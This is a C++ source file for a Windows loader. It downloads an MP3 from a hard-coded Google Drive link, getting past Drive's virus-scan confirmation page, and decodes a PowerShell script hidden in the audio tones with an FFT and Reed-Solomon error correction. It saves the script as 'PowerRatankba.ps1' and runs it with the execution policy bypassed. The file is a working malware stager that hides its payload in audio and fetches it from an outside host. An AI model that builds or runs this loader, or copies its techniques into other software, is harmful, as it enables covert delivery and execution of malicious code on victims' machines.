// Build: x86_64-w64-mingw32-g++ -O2 -std=c++17 mp3_to_file.cpp -o decode_mp3x.exe -static \
     -lwinhttp -lws2_32

#include <cstdio>
#include <cstdint>
#include <cstring>
#define _USE_MATH_DEFINES
#include <cmath>
#ifndef M_PI
#define M_PI 3.14159265358979323846
#endif
#include <string>
#include <vector>
#include <complex>
#include <fstream>
#include <iostream>
#include <algorithm>
#include <cstdlib>

#ifdef _WIN32
#include <windows.h>
#include <winhttp.h>
#endif

#define MINIMP3_IMPLEMENTATION
#define MINIMP3_ONLY_MP3
#define MINIMP3_NO_SIMD
#include "minimp3.h"

// ------------------------- Config (MUST match encoder) -------------------------
static const int    SAMPLE_RATE   = 44100;
static const double SYM_MS        = 50.0;

static const double BAND_A_BASE   = 1000.0;
static const double BAND_A_STEP   = 250.0;
static const double BAND_A_MIN    = BAND_A_BASE - 125.0;
static const double BAND_A_MAX    = BAND_A_BASE + 15 * BAND_A_STEP + 125.0;

static const double BAND_B_BASE   = 6000.0;
static const double BAND_B_STEP   = 250.0;
static const double BAND_B_MIN    = BAND_B_BASE - 125.0;
static const double BAND_B_MAX    = BAND_B_BASE + 15 * BAND_B_STEP + 125.0;

static const char   MAGIC[5]      = {'M','P','3','X',0};
static const int    ECC_BYTES     = 32;
static const int    RS_N          = 255;
static const int    RS_K          = 223;

// ===================== GF(2^8) + Reed-Solomon (255,223) =======================
namespace rs {
static uint8_t gf_exp[512];
static uint8_t gf_log[256];
static bool    gf_init_done = false;
static void gf_init() {
    if (gf_init_done) return;
    int x = 1;
    for (int i = 0; i < 255; ++i) {
        gf_exp[i] = (uint8_t)x;
        gf_log[x] = (uint8_t)i;
        x <<= 1;
        if (x & 0x100) x ^= 0x11d;
    }
    for (int i = 255; i < 512; ++i) gf_exp[i] = gf_exp[i - 255];
    gf_log[0] = 0;
    gf_init_done = true;
}
static inline uint8_t gf_mul(uint8_t a, uint8_t b) { if (!a||!b) return 0; return gf_exp[gf_log[a]+gf_log[b]]; }
static inline uint8_t gf_div(uint8_t a, uint8_t b) { if (!a) return 0; return gf_exp[(gf_log[a]+255-gf_log[b])%255]; }
static inline uint8_t gf_pow(uint8_t a, int n) { if (!a) return 0; int e=(gf_log[a]*n)%255; if(e<0)e+=255; return gf_exp[e]; }

static bool calc_syndromes(const uint8_t* msg, int n, int nsym, std::vector<uint8_t>& synd) {
    synd.assign(nsym, 0);
    bool clean = true;
    for (int i = 0; i < nsym; ++i) {
        uint8_t s = 0, x = gf_pow(2, i);
        for (int j = 0; j < n; ++j) s = (uint8_t)(gf_mul(s, x) ^ msg[j]);
        synd[i] = s; if (s) clean = false;
    }
    return clean;
}
static std::vector<uint8_t> berlekamp_massey(const std::vector<uint8_t>& synd) {
    int n=(int)synd.size(); std::vector<uint8_t> C(n+1,0),B(n+1,0),T; C[0]=1;B[0]=1;
    int L=0,m=1; uint8_t b=1;
    for (int i=0;i<n;++i){
        uint8_t d=synd[i]; for(int j=1;j<=L;++j) d^=gf_mul(C[j],synd[i-j]);
        if(d==0){++m;} else if(2*L<=i){T=C;uint8_t coef=gf_div(d,b);for(int j=0;j+m<=n;++j)C[j+m]^=gf_mul(coef,B[j]);L=i+1-L;B=T;b=d;m=1;}
        else{uint8_t coef=gf_div(d,b);for(int j=0;j+m<=n;++j)C[j+m]^=gf_mul(coef,B[j]);++m;}
    }
    C.resize(L+1); return C;
}
static bool chien_search(const std::vector<uint8_t>& locator,int n,std::vector<int>& err_pos){
    err_pos.clear(); int L=(int)locator.size()-1;
    for(int i=0;i<n;++i){uint8_t x_inv=gf_pow(2,(255-(i%255))%255),v=0;for(int j=L;j>=0;--j)v=(uint8_t)(gf_mul(v,x_inv)^locator[j]);if(v==0)err_pos.push_back(n-1-i);}
    return (int)err_pos.size()==L;
}
static bool forney(const std::vector<uint8_t>& synd,const std::vector<uint8_t>& locator,const std::vector<int>& err_pos,int n,std::vector<uint8_t>& mags){
    int nsym=(int)synd.size(); std::vector<uint8_t> omega(nsym,0);
    for(int i=0;i<nsym;++i){uint8_t s=0;for(int j=0;j<=i&&j<(int)locator.size();++j)s^=gf_mul(locator[j],synd[i-j]);omega[i]=s;}
    std::vector<uint8_t> deriv(locator.size()-1,0);
    for(size_t i=1;i<locator.size();++i)if(i&1)deriv[i-1]=locator[i];
    mags.assign(err_pos.size(),0);
    for(size_t e=0;e<err_pos.size();++e){
        int p=err_pos[e],exp=(n-1-p)%255;if(exp<0)exp+=255;
        uint8_t X=gf_pow(2,exp),X_inv=gf_pow(X,254);
        uint8_t num=0,den=0;
        for(int j=(int)omega.size()-1;j>=0;--j)num=(uint8_t)(gf_mul(num,X_inv)^omega[j]);
        for(int j=(int)deriv.size()-1;j>=0;--j)den=(uint8_t)(gf_mul(den,X_inv)^deriv[j]);
        if(den==0)return false; mags[e]=gf_mul(X,gf_div(num,den));
    }
    return true;
}
static bool decode_block(uint8_t* msg){
    gf_init(); std::vector<uint8_t> synd;
    if(calc_syndromes(msg,RS_N,ECC_BYTES,synd))return true;
    auto locator=berlekamp_massey(synd); std::vector<int> err_pos;
    if(!chien_search(locator,RS_N,err_pos))return false;
    if((int)err_pos.size()>ECC_BYTES/2)return false;
    std::vector<uint8_t> mags; if(!forney(synd,locator,err_pos,RS_N,mags))return false;
    for(size_t e=0;e<err_pos.size();++e)msg[err_pos[e]]^=mags[e];
    if(!calc_syndromes(msg,RS_N,ECC_BYTES,synd))return false;
    return true;
}
static bool decode(const std::vector<uint8_t>& raw,std::vector<uint8_t>& out){
    if(raw.empty()||raw.size()%RS_N!=0){std::cerr<<"[-] RS block size mismatch: "<<raw.size()<<" bytes\n";return false;}
    gf_init(); size_t nb=raw.size()/RS_N; out.clear(); out.reserve(nb*RS_K);
    std::vector<uint8_t> block(RS_N);
    for(size_t b=0;b<nb;++b){std::memcpy(block.data(),raw.data()+b*RS_N,RS_N);if(!decode_block(block.data())){std::cerr<<"[-] RS failed block "<<b<<"\n";return false;}out.insert(out.end(),block.begin(),block.begin()+RS_K);}
    return true;
}
} // namespace rs

// ------------------------------- Tiny FFT -------------------------------------
static void fft(std::vector<std::complex<double>>& a) {
    size_t n = a.size();
    if (n <= 1) return;
    for (size_t i = 1, j = 0; i < n; ++i) {
        size_t bit = n >> 1;
        for (; j & bit; bit >>= 1) j ^= bit;
        j ^= bit;
        if (i < j) std::swap(a[i], a[j]);
    }
    for (size_t len = 2; len <= n; len <<= 1) {
        double ang = -2.0 * M_PI / (double)len;
        std::complex<double> wlen(std::cos(ang), std::sin(ang));
        for (size_t i = 0; i < n; i += len) {
            std::complex<double> w(1.0, 0.0);
            for (size_t j = 0; j < len / 2; ++j) {
                auto u = a[i + j];
                auto v = a[i + j + len / 2] * w;
                a[i + j]           = u + v;
                a[i + j + len / 2] = u - v;
                w *= wlen;
            }
        }
    }
}
static void rfft_mag_pow2(const std::vector<double>& in, std::vector<double>& mag) {
    size_t n = 1; while (n < in.size()) n <<= 1;
    std::vector<std::complex<double>> a(n, std::complex<double>(0.0, 0.0));
    for (size_t i = 0; i < in.size(); ++i) a[i] = std::complex<double>(in[i], 0.0);
    fft(a); mag.resize(n / 2 + 1);
    for (size_t k = 0; k <= n / 2; ++k) mag[k] = std::abs(a[k]);
}

// ------------------------------ CRC32 (zlib) ----------------------------------
static uint32_t crc32_zlib(const uint8_t* data, size_t len) {
    static uint32_t table[256]; static bool init = false;
    if (!init) {
        for (uint32_t i = 0; i < 256; ++i) {
            uint32_t c = i; for (int k = 0; k < 8; ++k) c = (c & 1) ? (0xEDB88320u ^ (c >> 1)) : (c >> 1);
            table[i] = c;
        }
        init = true;
    }
    uint32_t c = 0xFFFFFFFFu;
    for (size_t i = 0; i < len; ++i) c = table[(c ^ data[i]) & 0xFF] ^ (c >> 8);
    return c ^ 0xFFFFFFFFu;
}

// --------------------------- MP3 → mono float PCM -----------------------------
static bool decode_mp3_to_pcm(const std::string& mp3_path,
                              std::vector<double>& pcm,
                              int& out_rate) {
    std::ifstream f(mp3_path, std::ios::binary);
    if (!f) { std::cerr << "[-] Cannot open " << mp3_path << "\n"; return false; }
    std::vector<uint8_t> data((std::istreambuf_iterator<char>(f)),
                               std::istreambuf_iterator<char>());
    if (data.size() < 4) { std::cerr << "[-] MP3 too small\n"; return false; }

    mp3dec_t mp3d;
    mp3dec_init(&mp3d);

    mp3dec_frame_info_t info{};
    std::vector<int16_t> pcm16;
    pcm16.reserve(data.size() * 2);

    int offset = 0;
    while (offset < (int)data.size()) {
        int16_t frame[MINIMP3_MAX_SAMPLES_PER_FRAME];
        int samples = mp3dec_decode_frame(&mp3d, data.data() + offset,
                                          (int)data.size() - offset,
                                          frame, &info);
        if (info.frame_bytes == 0) break;
        offset += info.frame_bytes;
        if (samples > 0) {
            pcm16.insert(pcm16.end(), frame, frame + samples * info.channels);
        }
    }

    if (pcm16.empty()) {
        std::cerr << "[-] No audio decoded from MP3\n";
        return false;
    }

    out_rate = info.hz > 0 ? info.hz : SAMPLE_RATE;
    int channels = info.channels > 0 ? info.channels : 1;
    size_t frames = pcm16.size() / channels;

    pcm.resize(frames);
    for (size_t i = 0; i < frames; ++i) {
        double s = 0.0;
        for (int c = 0; c < channels; ++c)
            s += pcm16[i * channels + c] / 32768.0;
        pcm[i] = s / channels;
    }
    return true;
}

// ------------------ Demodulate one symbol to a byte ---------------------------
static uint8_t demod_symbol(const double* sym, int sps, int framerate,
                            const std::vector<double>& freqs,
                            const std::vector<size_t>& idx_a,
                            const std::vector<size_t>& idx_b,
                            std::vector<double>& mag) {
    std::vector<double> s(sym, sym + sps);
    rfft_mag_pow2(s, mag);

    size_t best_a = idx_a[0], best_b = idx_b[0];
    double va = mag[best_a], vb = mag[best_b];
    for (size_t k : idx_a) if (mag[k] > va) { va = mag[k]; best_a = k; }
    for (size_t k : idx_b) if (mag[k] > vb) { vb = mag[k]; best_b = k; }

    int hi = (int)std::lround((freqs[best_a] - BAND_A_BASE) / BAND_A_STEP);
    int lo = (int)std::lround((freqs[best_b] - BAND_B_BASE) / BAND_B_STEP);
    if (hi < 0) hi = 0; if (hi > 15) hi = 15;
    if (lo < 0) lo = 0; if (lo > 15) lo = 15;
    return (uint8_t)((hi << 4) | lo);
}

// ------------------ Try a candidate PCM offset; check first block magic -------
static bool check_offset(const std::vector<double>& audio,
                         size_t offset, int sps, int framerate,
                         const std::vector<double>& freqs,
                         const std::vector<size_t>& idx_a,
                         const std::vector<size_t>& idx_b) {
    if (offset + (size_t)sps * RS_N > audio.size()) return false;

    std::vector<uint8_t> raw(RS_N);
    std::vector<double> mag;
    for (int s = 0; s < RS_N; ++s) {
        raw[s] = demod_symbol(audio.data() + offset + (size_t)s * sps,
                              sps, framerate, freqs, idx_a, idx_b, mag);
    }

    std::cerr.setstate(std::ios::failbit);
    std::vector<uint8_t> decoded;
    bool ok = rs::decode(raw, decoded);
    std::cerr.clear();
    if (!ok) return false;
    if (decoded.size() < 4) return false;
    return std::memcmp(decoded.data(), MAGIC, 4) == 0;
}

// --------------------------------- decode PCM ---------------------------------
static bool decode_pcm(const std::vector<double>& audio_in,
                       size_t offset,
                       int framerate,
                       const std::string& out_path) {
    int sps = (int)std::lround(framerate * (SYM_MS / 1000.0));
    size_t n_sym = (audio_in.size() - offset) / (size_t)sps;
    if (n_sym == 0) { std::cerr << "[-] Audio too short\n"; return false; }

    size_t nfft = 1;
    while (nfft < (size_t)sps) nfft <<= 1;
    size_t nbin = nfft / 2 + 1;
    std::vector<double> freqs(nbin);
    for (size_t k = 0; k < nbin; ++k)
        freqs[k] = (double)k * framerate / (double)nfft;

    std::vector<size_t> idx_a, idx_b;
    for (size_t k = 0; k < nbin; ++k) {
        if (freqs[k] >= BAND_A_MIN && freqs[k] <= BAND_A_MAX) idx_a.push_back(k);
        if (freqs[k] >= BAND_B_MIN && freqs[k] <= BAND_B_MAX) idx_b.push_back(k);
    }
    if (idx_a.empty() || idx_b.empty()) { std::cerr << "[-] Band masks empty\n"; return false; }

    std::vector<uint8_t> raw_bytes;
    raw_bytes.reserve(n_sym);
    std::vector<double> mag;
    for (size_t s = 0; s < n_sym; ++s) {
        raw_bytes.push_back(demod_symbol(audio_in.data() + offset + s * sps,
                                         sps, framerate, freqs, idx_a, idx_b, mag));
    }
    std::cout << "[+] Recovered " << raw_bytes.size() << " raw bytes\n";

    size_t rem = raw_bytes.size() % RS_N;
    if (rem != 0) {
        std::cout << "[+] Padding last RS block: " << (RS_N - rem) << " zero bytes\n";
        raw_bytes.resize(raw_bytes.size() + (RS_N - rem), 0);
    }

    size_t n_codewords = raw_bytes.size() / RS_N;
    if (n_codewords == 0) { std::cerr << "[-] Not enough for one RS block\n"; return false; }

    std::vector<uint8_t> payload;
    if (!rs::decode(raw_bytes, payload)) return false;

    std::cout << "[+] Payload size: " << payload.size() << " bytes\n";
    std::cout << "[+] Payload start: ";
    for (size_t i = 0; i < std::min<size_t>(16, payload.size()); ++i) {
        char b[4];
        snprintf(b, sizeof(b), "%02X ", payload[i]);
        std::cout << b;
    }
    std::cout << "\n";

    if (payload.size() < 12 || std::memcmp(payload.data(), MAGIC, 4) != 0) {
        std::cerr << "[-] Magic missing\n";
        return false;
    }

    uint32_t length = ((uint32_t)payload[4] << 24) | ((uint32_t)payload[5] << 16) |
                      ((uint32_t)payload[6] << 8)  |  (uint32_t)payload[7];
    uint32_t crc_expected = ((uint32_t)payload[8]  << 24) | ((uint32_t)payload[9]  << 16) |
                            ((uint32_t)payload[10] << 8)  |  (uint32_t)payload[11];
    std::cout << "[+] Header length: " << length << " bytes\n";

    if (12 + (size_t)length > payload.size()) {
        std::cerr << "[-] Length field (" << length << ") exceeds payload\n";
        return false;
    }

    const uint8_t* data = payload.data() + 12;
    uint32_t crc_actual = crc32_zlib(data, length);
    if (crc_actual != crc_expected) {
        std::cerr << "[-] CRC mismatch: expected 0x" << std::hex << crc_expected
                  << ", got 0x" << crc_actual << std::dec << "\n";
        return false;
    }

    std::ofstream ofs(out_path, std::ios::binary);
    if (!ofs) { std::cerr << "[-] cannot write " << out_path << "\n"; return false; }
    ofs.write(reinterpret_cast<const char*>(data), length);
    ofs.close();

    std::cout << "[+] OK: " << out_path << " (" << length << " bytes) CRC32=0x"
              << std::hex << crc_actual << std::dec << "\n";
    return true;
}

// ===================== GOOGLE DRIVE DOWNLOAD (WinHTTP) ========================
#ifdef _WIN32

// Extract the FILE_ID from a Google Drive share link like:
//   https://drive.google.com/file/d/<FILE_ID>/view?usp=sharing
// or the short form:
//   https://drive.google.com/open?id=<FILE_ID>
static std::string gdrive_extract_id(const std::string& url) {
    // /file/d/<ID>/
    size_t p = url.find("/file/d/");
    if (p != std::string::npos) {
        size_t start = p + 8;
        size_t end = url.find('/', start);
        if (end == std::string::npos) end = url.find('?', start);
        if (end == std::string::npos) end = url.size();
        return url.substr(start, end - start);
    }
    // ?id=<ID> or &id=<ID>
    p = url.find("id=");
    if (p != std::string::npos) {
        size_t start = p + 3;
        size_t end = url.find('&', start);
        if (end == std::string::npos) end = url.size();
        return url.substr(start, end - start);
    }
    return "";
}

// Raw WinHTTP GET returning either body or a redirect Location.
static bool winhttp_get_ex(const std::string& url, std::string& body,
                           std::string* redirect_loc = nullptr,
                           const std::wstring& headers = L"") {
    body.clear();
    std::string host, path;
    bool https = false;
    size_t pos = 0;
    if (url.rfind("https://", 0) == 0) { https = true; pos = 8; }
    else if (url.rfind("http://", 0) == 0) { https = false; pos = 7; }
    else return false;
    size_t slash = url.find('/', pos);
    if (slash == std::string::npos) { host = url.substr(pos); path = "/"; }
    else { host = url.substr(pos, slash - pos); path = url.substr(slash); }

    std::wstring whost(host.begin(), host.end()), wpath(path.begin(), path.end());
    HINTERNET hSession = WinHttpOpen(L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) return false;
    HINTERNET hConnect = WinHttpConnect(hSession, whost.c_str(),
        https ? INTERNET_DEFAULT_HTTPS_PORT : INTERNET_DEFAULT_HTTP_PORT, 0);
    if (!hConnect) { WinHttpCloseHandle(hSession); return false; }
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", wpath.c_str(),
        NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, https ? WINHTTP_FLAG_SECURE : 0);
    if (!hRequest) { WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession); return false; }

    BOOL ok;
    if (!headers.empty())
        ok = WinHttpSendRequest(hRequest, headers.c_str(), (DWORD)-1L, WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
    else
        ok = WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
    if (ok) ok = WinHttpReceiveResponse(hRequest, NULL);
    if (!ok) { WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession); return false; }

    DWORD status = 0, sz = sizeof(status);
    WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                        WINHTTP_HEADER_NAME_BY_INDEX, &status, &sz, WINHTTP_NO_HEADER_INDEX);

    // Follow redirects
    if (status >= 300 && status < 400 && redirect_loc) {
        wchar_t locbuf[2048];
        DWORD locsz = sizeof(locbuf);
        if (WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_LOCATION, WINHTTP_HEADER_NAME_BY_INDEX,
                                locbuf, &locsz, WINHTTP_NO_HEADER_INDEX)) {
            int n = WideCharToMultiByte(CP_UTF8, 0, locbuf, -1, NULL, 0, NULL, NULL);
            std::string loc(n > 0 ? n - 1 : 0, '\0');
            if (n > 1) WideCharToMultiByte(CP_UTF8, 0, locbuf, -1, &loc[0], n - 1, NULL, NULL);
            *redirect_loc = loc;
        }
        WinHttpCloseHandle(hRequest); WinHttpCloseHandle(hConnect); WinHttpCloseHandle(hSession);
        return true;
    }

    DWORD dwSize = 0;
    do {
        dwSize = 0;
        if (!WinHttpQueryDataAvailable(hRequest, &dwSize)) break;
        if (dwSize == 0) break;
        std::vector<char> buf(dwSize);
        DWORD got = 0;
        if (WinHttpReadData(hRequest, buf.data(), dwSize, &got)) body.append(buf.data(), got);
    } while (dwSize > 0);

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    return true;
}

// Follow up to 10 redirects. Returns the final URL and its body.
static bool winhttp_get_follow(const std::string& url, std::string& body,
                               std::string& final_url) {
    std::string cur = url;
    for (int i = 0; i < 10; ++i) {
        std::string loc;
        if (!winhttp_get_ex(cur, body, &loc)) return false;
        if (loc.empty()) { final_url = cur; return true; }
        if (loc.rfind("http://", 0) == 0 || loc.rfind("https://", 0) == 0) {
            cur = loc;
        } else if (!loc.empty() && loc[0] == '/') {
            // Relative — use current host
            size_t p = cur.find("://");
            size_t slash = cur.find('/', p + 3);
            std::string base = (slash == std::string::npos) ? cur : cur.substr(0, slash);
            cur = base + loc;
        } else {
            final_url = cur;
            return true;
        }
    }
    return false;
}

// Download a Google Drive file directly to disk.
// Handles the "large file virus scan" HTML confirmation page by parsing
// the "confirm=<token>" form field and re-requesting with it.
static bool download_google_drive(const std::string& share_url,
                                  const std::string& out_file) {
    std::string id = gdrive_extract_id(share_url);
    if (id.empty()) {
        std::cerr << "[-] Could not extract Google Drive file ID from URL\n";
        return false;
    }
    std::cout << "[+] Google Drive file ID: " << id << "\n";

    std::string dl_url = "https://drive.google.com/uc?export=download&id=" + id;
    std::string body, final_url;
    if (!winhttp_get_follow(dl_url, body, final_url)) {
        std::cerr << "[-] WinHTTP request to Google Drive failed\n";
        return false;
    }
    std::cout << "[+] Got " << body.size() << " bytes from Drive\n";

    // Check for "virus scan" confirmation page. If HTML, parse confirm token.
    if (body.size() < 1000000 &&
        body.find("<html") != std::string::npos &&
        body.find("confirm=") != std::string::npos) {
        // Extract uuid token from action="/uc?...&amp;confirm=<UUID>&amp;uuid=<UUID>"
        size_t p = body.find("confirm=");
        size_t start = p + 8;
        size_t end = start;
        while (end < body.size() &&
               ((body[end] >= '0' && body[end] <= '9') ||
                (body[end] >= 'a' && body[end] <= 'z') ||
                (body[end] >= 'A' && body[end] <= 'Z') ||
                body[end] == '-' || body[end] == '_'))
            end++;
        std::string confirm = body.substr(start, end - start);

        std::string uuid;
        size_t up = body.find("uuid=");
        if (up != std::string::npos) {
            size_t us = up + 5;
            size_t ue = us;
            while (ue < body.size() &&
                   ((body[ue] >= '0' && body[ue] <= '9') ||
                    (body[ue] >= 'a' && body[ue] <= 'z') ||
                    (body[ue] >= 'A' && body[ue] <= 'Z') ||
                    body[ue] == '-' || body[ue] == '_'))
                ue++;
            uuid = body.substr(us, ue - us);
        }

        std::string dl2 = "https://drive.google.com/uc?export=download&confirm=" +
                          confirm + "&id=" + id;
        if (!uuid.empty()) dl2 += "&uuid=" + uuid;
        std::cout << "[+] Following virus-scan confirmation ...\n";
        if (!winhttp_get_follow(dl2, body, final_url)) {
            std::cerr << "[-] Confirmation request failed\n";
            return false;
        }
    }

    if (body.size() < 1000) {
        std::cerr << "[-] Downloaded file looks too small (" << body.size() << " bytes)\n";
        return false;
    }

    std::ofstream ofs(out_file, std::ios::binary);
    if (!ofs) { std::cerr << "[-] Cannot write " << out_file << "\n"; return false; }
    ofs.write(body.data(), body.size());
    ofs.close();
    std::cout << "[+] Saved " << out_file << " (" << body.size() << " bytes)\n";
    return true;
}

#endif // _WIN32

// Run PowerRatankba.ps1 with PowerShell
static void run_ps1(const std::string& ps1_path) {
    std::cout << "[+] Running PowerShell: " << ps1_path << "\n";
#ifdef _WIN32
    std::string cmd = "powershell -NoProfile -ExecutionPolicy Bypass -File \"" + ps1_path + "\"";
#else
    std::string cmd = "pwsh -NoProfile -ExecutionPolicy Bypass -File \"" + ps1_path + "\"";
#endif
    int rc = std::system(cmd.c_str());
    std::cout << "[+] PowerShell exit code: " << rc << "\n";
}

// --------------------------------- main ---------------------------------------
int main() {
    const std::string DRIVE_URL =
        "https://drive.google.com/file/d/1QcFQxpoI9Z2AuLm-ifRL7kL8zFasYE9Y/view?usp=sharing";
    const std::string input  = "poc.MP3";
    const std::string output = "PowerRatankba.ps1";

#ifdef _WIN32
    // Ensure current directory is where the exe lives
    {
        wchar_t buf[MAX_PATH];
        DWORD n = GetModuleFileNameW(NULL, buf, MAX_PATH);
        if (n > 0) {
            std::wstring ws(buf, n);
            size_t pos = ws.find_last_of(L"\\/");
            if (pos != std::wstring::npos) {
                ws = ws.substr(0, pos);
                SetCurrentDirectoryW(ws.c_str());
            }
        }
    }

    // Step 1: Download poc.MP3 from Google Drive
    std::cout << "[+] Fetching poc.MP3 from Google Drive ...\n";
    if (!download_google_drive(DRIVE_URL, input)) {
        std::cerr << "[-] Download failed.\n";
        std::ifstream chk(input, std::ios::binary);
        if (!chk.good()) {
            std::cerr << "[-] No " << input << " available. Aborting.\n";
            return 1;
        }
        std::cout << "[!] Using existing " << input << "\n";
    }

    // Step 2: Decode the MP3 with minimp3
    std::cout << "[+] Decoding MP3 " << input << " ...\n";
    std::vector<double> audio;
    int framerate = 0;
    if (!decode_mp3_to_pcm(input, audio, framerate)) return 1;

    std::cout << "[+] PCM: " << audio.size() << " samples @ " << framerate << " Hz\n";

    int sps = (int)std::lround(framerate * (SYM_MS / 1000.0));
    size_t nfft = 1;
    while (nfft < (size_t)sps) nfft <<= 1;
    size_t nbin = nfft / 2 + 1;
    std::vector<double> freqs(nbin);
    for (size_t k = 0; k < nbin; ++k)
        freqs[k] = (double)k * framerate / (double)nfft;

    std::vector<size_t> idx_a, idx_b;
    for (size_t k = 0; k < nbin; ++k) {
        if (freqs[k] >= BAND_A_MIN && freqs[k] <= BAND_A_MAX) idx_a.push_back(k);
        if (freqs[k] >= BAND_B_MIN && freqs[k] <= BAND_B_MAX) idx_b.push_back(k);
    }

    std::vector<size_t> candidates = {0, 576, 1105, 1152, 2205, 1105/2, 576/2, 1728, 2304, 4410};
    for (size_t o = 0; o < (size_t)sps; o += 64) candidates.push_back(o);

    size_t good_offset = (size_t)-1;
    for (size_t off : candidates) {
        if (check_offset(audio, off, sps, framerate, freqs, idx_a, idx_b)) {
            good_offset = off;
            std::cout << "[+] Found alignment at offset " << off << "\n";
            break;
        }
    }

    if (good_offset == (size_t)-1) {
        std::cout << "[!] No offset produced MP3X magic; trying offset 0\n";
        good_offset = 0;
    }

    bool ok = decode_pcm(audio, good_offset, framerate, output);
    if (!ok) {
        std::cerr << "[-] Decoding failed.\n";
        return 1;
    }

    run_ps1(output);
    return 0;
#else
    std::cerr << "[-] Windows-only build\n";
    return 1;
#endif
}
